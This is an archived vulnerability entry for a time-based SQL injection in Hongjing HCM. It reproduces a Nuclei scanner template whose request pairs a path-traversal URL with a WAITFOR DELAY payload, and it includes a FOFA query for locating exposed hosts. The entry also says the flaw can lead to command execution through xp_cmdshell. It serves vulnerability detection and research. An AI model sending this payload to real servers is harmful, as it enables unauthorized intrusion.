---
title: 'hjsoft-hcm-tb-sqli: Hongjing HCM - Time-Based Sql Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hongjing HCM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hjsoft/hjsoft-hcm-tb-sqli.yaml
biupoc_url: https://poc.biu.life/ti/aOQZtlACTkbf4I1PFzWkr1NGCtB9EN6KfcmFZTIfiJGH7N0IbZUZ5iNRF2i8WGO59nb9oS66m2zwPs9a54n_Ax4vd7WPXaLD2bNgZJ7Ato43c1Y
references:
- https://s4e.io/tools/hongjing-hcm-time-based-sql-injection-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hjsoft-hcm-tb-sqli.yaml
---

# hjsoft-hcm-tb-sqli: Hongjing HCM - Time-Based Sql Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aOQZtlACTkbf4I1PFzWkr1NGCtB9EN6KfcmFZTIfiJGH7N0IbZUZ5iNRF2i8WGO59nb9oS66m2zwPs9a54n_Ax4vd7WPXaLD2bNgZJ7Ato43c1Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hongjing HCM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the /gz/LoadOtherTreeServlet interface of Hongjing HCM. Unauthenticated remote attackers can use the SQL injection vulnerability with the database xp_cmdshell to execute arbitrary commands and control the server. After analysis and judgment, the vulnerability is easy to exploit and it is recommended to be fixed as soon as possible.

## PoC

```yaml
id: hjsoft-hcm-tb-sqli

info:
  name: Hongjing HCM - Time-Based Sql Injection
  author: s4e-io
  severity: high
  description: |
    There is a SQL injection vulnerability in the /gz/LoadOtherTreeServlet interface of Hongjing HCM. Unauthenticated remote attackers can use the SQL injection vulnerability with the database xp_cmdshell to execute arbitrary commands and control the server. After analysis and judgment, the vulnerability is easy to exploit and it is recommended to be fixed as soon as possible.
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%AE%8F%E6%99%AFeHR%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3LoadOtherTreeServlet%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="HJSOFT-HCM"
  tags: time-based-sqli,sqli,hjsoft,management-system,vuln

http:
  - raw:
      - |
        @timeout: 20s
        GET /w_selfservice/oauthservlet/%2e./.%2e/gz/LoadOtherTreeServlet?modelflag=4&budget_id=1%29%3BWAITFOR+DELAY+%270%3A0%3A6%27--&flag=1 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "duration>=6"
          - 'contains_all(body,"TreeNode","tab_id")'
          - 'contains(header,"text/xml")'
          - "status_code == 200"
        condition: and
# digest: 4b0a00483046022100bc206b8b887238ac0e4009f5452ab8110ef66fdceebaed6be90e9df2ee061495022100943bc83d161e1c7e5cf64004a586069e5ebe942b73d8e61191cc423310488c7c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hjsoft-hcm-tb-sqli-hongjing-hcm-time-based-sql-injection.yaml`](../../pocs/2025/2025_hjsoft-hcm-tb-sqli-hongjing-hcm-time-based-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hjsoft/hjsoft-hcm-tb-sqli.yaml
- https://s4e.io/tools/hongjing-hcm-time-based-sql-injection-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hjsoft-hcm-tb-sqli.yaml
